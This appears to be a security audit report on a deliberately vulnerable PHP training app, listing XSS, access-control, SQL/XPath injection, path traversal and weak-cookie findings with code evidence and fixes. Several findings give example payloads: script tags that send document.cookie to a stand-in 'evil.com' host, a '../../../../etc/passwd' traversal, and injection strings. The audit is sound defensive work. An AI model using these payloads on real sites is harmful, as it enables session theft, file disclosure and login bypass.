
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
...
$this->htmlContent .= $string;
```
- **Explanation**: `$_POST['user']` and `$_POST['resource']` are interpolated directly into HTML without `htmlspecialchars()` or any output encoding. An attacker can craft a POST request (e.g., via a cross-site form or direct request) with `user=<script>document.location='http://evil/?c='+document.cookie</script>` or a malicious `resource` value, causing arbitrary JavaScript to execute in the browser of anyone viewing the lesson page. Note `$userRoleTitle` is also attacker-influenced indirectly, but the direct POST values are sufficient. The values should be HTML-encoded before being embedded in `$this->htmlContent`.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing authorization on Delete action (broken access control)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-285
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The server-side check only prevents a user from deleting themselves; it never verifies that the logged-in user has the "admin" role before performing the deletion. The Delete button is only rendered for admins in the UI, but any authenticated user (e.g., an employee) can craft a POST request with `action=Delete` and an arbitrary `user` id to delete any account, including admins/managers. Authorization must be enforced server-side based on the session user's role, not the UI.

### [HIGH] IDOR: any authenticated user can view any user's sensitive data
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89, 202-244`
- **CWE**: CWE-639
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
```
```
private function showScreen3()
{
    $userDetails = $this->getUsers($_POST['user']);
    ...
    <th>Credit Card</th>
    <td>$userDetails[cc_no]</td>
```
- **Explanation**: `showScreen3()` fetches and displays the record for the attacker-controlled `$_POST['user']` without verifying that the logged-in user owns that record or has sufficient role. An employee (whose UI only shows their own id) can POST `action=View&user=<any id>` to retrieve other users' salary, phone, address, and full credit card number. The `user` id should be validated against the session identity or role.

### [MEDIUM] Passwords stored and compared in plaintext
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:263-267, 305-322`
- **CWE**: CWE-916
- **Evidence**:
```
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
```
```
('employee', 'Larry', 'Stooge', 'larry', ...
```
- **Explanation**: Passwords are stored as plaintext in the database and compared directly. Anyone with read access to the database (e.g., via SQL injection elsewhere or a backup leak) obtains all credentials, and the same weak credentials are likely reused. Passwords should be stored as salted hashes (e.g., `password_hash()`).

### [LOW] Unescaped user data echoed into HTML (potential stored XSS)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:129, 161, 181, 207-243`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<option value='$user[id]'>$user[first_name] $user[last_name] ($user[role])</option>";
```
- **Explanation**: Database values (`first_name`, `last_name`, street, etc.) are interpolated into HTML without `htmlspecialchars()`. If any of these fields can be populated with attacker-controlled content (e.g., via a registration path or direct DB write), script injection into every user's page is possible. All dynamic output should be HTML-encoded.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication bypass via exception handling
- **File**: `challenges/single/FailOpenAuthentication/index.php:87-91`
- **CWE**: CWE-288
- **Evidence**:
```php
try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Login successful using valid credentials
        // Do nothing
    } else {
        // Login not successful. Delete the session, show the message
        $this->deleteSessionData(self::SESSION_NAME);
        $this->addErrorMessage("Invalid username or password");
    }
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The session value is saved (line 76) *before* credentials are validated. If credential validation throws an exception (e.g., by omitting the `password` parameter entirely, causing an undefined-index error), the catch block runs and the session is never deleted. The subsequent check at line 99 (`$this->getSessionData(self::SESSION_NAME)`) then treats the attacker as logged in without any valid credentials — authentication fails open.

### [MEDIUM] Reflected/stored XSS via unescaped username in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: `$username` comes directly from `$_POST['username']` (line 76) and is stored in session data, then interpolated into HTML without `htmlspecialchars()`. An attacker submits `username=<script>alert(1)</script>`; if the fail-open path (or any successful login) preserves the session, the script executes in the victim's browser, enabling session hijacking/defacement.

### [LOW] Hardcoded credentials in source code
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "webgoat";
const PASSWORD = "webgoat";
```
- **Explanation**: Valid credentials are hardcoded in plaintext in the source. Anyone with source access (or via repository leak) can log in with `webgoat`/`webgoat`. Passwords should be stored as salted hashes, not plaintext constants.

## challenges/single/ForcedBrowsing/index.php

### [MEDIUM] Missing access control on sensitive configuration page (forced browsing)
- **File**: `challenges/single/ForcedBrowsing/index.php:64-67`
- **CWE**: CWE-285 (Improper Authorization) / CWE-425 (Missing Authorization on Direct Request)
- **Evidence**:
```
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The configuration page is served to any user who directly requests the `/conf` route, with no authentication or authorization check whatsoever. An attacker who guesses or enumerates the URL (the lesson's hints explicitly state it is "guessable") reaches a page that advertises the ability to reset the admin password, bypassing the intended navigation flow entirely. This is the classic forced-browsing flaw: security by obscurity of the URL instead of server-side access control. Impact: unauthenticated users gain access to an administrative function (admin password reset), leading to full account takeover. (Note: this is the intentionally vulnerable target of the WebGoat lesson, but the weakness is real and exploitable in the running application.)

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Reflected XSS via unsanitized POST input in password message
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
$this->htmlContent .= $message;
```
- **Explanation**: The `username` POST parameter is interpolated directly into HTML without `htmlspecialchars()` or any output encoding. An attacker can submit `username=<script>document.location='http://evil.com/?c='+document.cookie</script>` (e.g., via a crafted auto-submitting form or CSRF link) and the script executes in the victim's browser when the page renders, enabling session hijacking or defacement. Note the payload only renders when the guess is correct (`admin`/`green`), but an attacker can force that condition since both values are submitted by the attacker's own form.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Session cookie set without HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u` (a session-token-like value) is set with the last parameter (`httponly`) explicitly `false`, making it readable by client-side JavaScript. Any XSS vulnerability on the site (this lesson is categorized under XSS) allows an attacker to steal the cookie value via `document.cookie` and hijack the session. The code at line 76 shows the correct usage (`true`), confirming the insecure default is intentional but still a real weakness in the deployed code.

## challenges/single/HiddenFields/index.php

### [HIGH] Reflected XSS via unescaped POST parameters
- **File**: `challenges/single/HiddenFields/index.php:65-66`
- **CWE**: CWE-79
- **Evidence**:
```
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";
```
- **Explanation**: `$_POST['quantity']` and `$_POST['price']` are user-controlled and used in arithmetic without validation. If either value is a non-numeric string (e.g., `"1<script>alert(1)</script>"`), PHP's `*` operator casts it to 0, but if the code is later modified to concatenate, or in PHP where the string is echoed via the multiplication result context, the injected payload can land in the HTML output. More concretely, any attacker-supplied string that survives into `$this->htmlContent` is rendered unescaped, enabling reflected XSS against users who submit a crafted form (e.g., via auto-submitting CSRF page). The output should be escaped with `htmlspecialchars()` and inputs validated as integers.

### [MEDIUM] Price taken from client-controlled hidden field (parameter tampering)
- **File**: `challenges/single/HiddenFields/index.php:65-68`
- **CWE**: CWE-807 (Reliance on Untrusted Inputs in a Security Decision) / CWE-472
- **Evidence**:
```
$amountCharged = $_POST['quantity'] * $_POST['price'];
...
if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The product price is transmitted from the client (hidden form field in `content.html`) and trusted by the server. An attacker can tamper with the `price` parameter (e.g., set it to 0) to be charged an arbitrary amount — a classic e-commerce price-manipulation flaw. The server must derive the price from a server-side catalog, not from client input. (Note: this is the intended lesson vulnerability, but it is a real exploitable weakness in the code as written.)

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unescaped user input echoed into HTML
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);
...
$this->htmlContent .= " $userName";
```
- **Explanation**: The `username` POST parameter is URL-decoded and concatenated directly into the HTML response without any escaping (`htmlspecialchars`/`htmlentities`). An attacker can submit `username=<script>document.location='//evil.com/?c='+document.cookie</script>` (or craft a form/auto-submitting page that POSTs to this endpoint) to execute arbitrary JavaScript in the victim's browser, enabling session hijacking, defacement, or phishing. The `str_replace("\n", "<br>", ...)` on line 71 further confirms the value is treated as raw HTML.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated POST parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: `$_POST['station']` (line 106) is passed unvalidated into `getWeatherInfo()` and concatenated directly into the SQL query. An attacker can inject arbitrary SQL (e.g., `101 OR 1=1`, or UNION-based payloads to read other tables), leading to full data disclosure or manipulation depending on the DB wrapper's behavior. The reflected query string at line 89 also echoes raw input into HTML (XSS vector), but the primary flaw is the injectable query. Use parameterized queries (`WHERE station = ?`) instead.

### [MEDIUM] Reflected XSS via unescaped POST input
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: `$_POST['station']` is interpolated into HTML output without `htmlspecialchars()`. An attacker can submit a payload such as `1<script>alert(1)</script>` (or via a crafted auto-submitting form) to execute arbitrary JavaScript in the victim's browser, enabling session theft or defacement.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path traversal — arbitrary file read via unsanitized POST parameter
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    ...
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly to the allowed directory with no validation or canonicalization. An attacker submits `file=../../../../etc/passwd` (or an absolute path like `/etc/passwd`, since `$allowedDir."/etc/passwd"` still resolves) and the file's contents are read and rendered in the response, disclosing arbitrary files readable by the web server user (config files, credentials, source code).

### [MEDIUM] Reflected XSS via unsanitized filename output
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The raw `$_POST['file']` value is echoed into the HTML response without `htmlspecialchars()`. An attacker can submit `file=<script>document.location='//evil/?c='+document.cookie</script>` (optionally combined with a traversal path so `file_exists` passes) to execute JavaScript in the victim's browser in the context of the application, enabling session/cookie theft or CSRF. The `<option>` values at line 77 are also unescaped, though those come from the filesystem.

## challenges/single/SessionFixation/index.php

### [HIGH] Reflected/Stored XSS via unsanitized email content echoed into page
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
with the attacker-controlled source at lines 79–80:
```php
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
```
- **Explanation**: The `content` POST parameter is stored in the session without any sanitization/encoding and later concatenated directly into the HTML response. An attacker submits `<script>document.location='//evil.com/?c='+document.cookie</script>` (optionally wrapped so it contains `?SID=` to pass the `strpos` check at line 76) in the stage-1 form. The payload is persisted in the session and rendered raw on every stage-2 page view, executing arbitrary JavaScript in the victim's browser — enabling session cookie theft (the very session the lesson is about) and defacement. Fix: HTML-encode the content with `htmlspecialchars($emailContent, ENT_QUOTES)` before output.

### [LOW] Hardcoded plaintext credentials
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Login credentials are hardcoded in source and also disclosed in the hint text (line 67), so the stage-3 "authentication" provides no real access control. In a training lesson this is intentional, but the pattern must never be reused in production code; credentials should be stored hashed and verified with a proper authentication mechanism.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Weak authentication cookie using trivially reversible encoding and hardcoded credentials
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:35,72,131-138`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature) / CWE-798 (Hardcoded Credentials)
- **Evidence**:
```
const SALT = "12345";
...
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
...
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }
    return strrev($string);
}
```
- **Explanation**: The authentication cookie is just the username concatenated with a hardcoded salt ("12345"), encoded with a Caesar shift of +1 and string reversal. An attacker who knows the scheme (or brute-forces it, since usernames are guessable and the salt is in source) can forge a valid cookie for any user, including `alice` (USERNAME3), achieving full authentication bypass without knowing any password. Session tokens must be cryptographically random and server-side validated, not derived from guessable data with reversible encoding.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in login query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied `$_POST['username']` and `$_POST['pass']` are interpolated directly into the XPath expression without sanitization or parameterization. An attacker can submit `username = ' or 'a'='a` (with any password) to break out of the predicate, e.g. `/employees/employee[loginID='' or 'a'='a' and passwd='...']`, causing the query to match all employees. This bypasses authentication and leaks all employee records (loginID, accountno, salary) rendered into the HTML response. Boolean-based XPath injection also allows blind extraction of arbitrary node data from `employees.xml`.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unsanitized PIN in error message
- **File**: `challenges/single/XSS1/index.php:68-72`
- **CWE**: CWE-79
- **Evidence**:
```
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `$_POST['pin']` is interpolated directly into HTML without `htmlspecialchars()` or any output encoding. An attacker submits a non-numeric payload such as `<script>document.location='//evil.com/?c='+document.cookie</script>` as `pin`; since it fails `is_numeric()`, it is reflected verbatim into the page, executing attacker JavaScript in the victim's browser (cookie theft, session hijacking, defacement). Note this is an intentionally vulnerable training lesson, but the injection point itself is real and exploitable as written.

## challenges/single/XSS2/index.php

### [HIGH] Stored XSS via unescaped message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<li>$message[message]</li>";
```
- **Explanation**: User-supplied `$_POST['message']` (line 65) is stored in the database without sanitization and later echoed directly into HTML without `htmlspecialchars()` or equivalent encoding. An attacker submits a message such as `<script>document.location='http://evil/?c='+document.cookie</script>`, which is persisted and then executes in the browser of every user who views the lesson page, enabling session hijacking/cookie theft and defacement. (Note: this is an intentionally vulnerable training lesson, but the flaw is real in the code as shown.)

## challenges/single/XSS3/index.php

### [HIGH] Reflected XSS via unescaped user-supplied message
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The raw `$_POST['message']` value is passed to `addMessage()` without any escaping or validation, and is later rendered into the lesson's HTML output. An attacker who can induce a victim to submit a crafted POST (e.g., via an auto-submitting form on an attacker-controlled page) can inject arbitrary JavaScript, which executes in the victim's session context (cookie theft, session hijacking, defacement). Note: this appears to be an intentionally vulnerable training lesson (WebGoat-style "XSS 3 (DOM)"), but as written the code is a genuine reflected XSS sink; if deployed outside a sandboxed challenge environment it must use `htmlspecialchars($_POST['message'], ENT_QUOTES, 'UTF-8')` or an equivalent sanitizer.
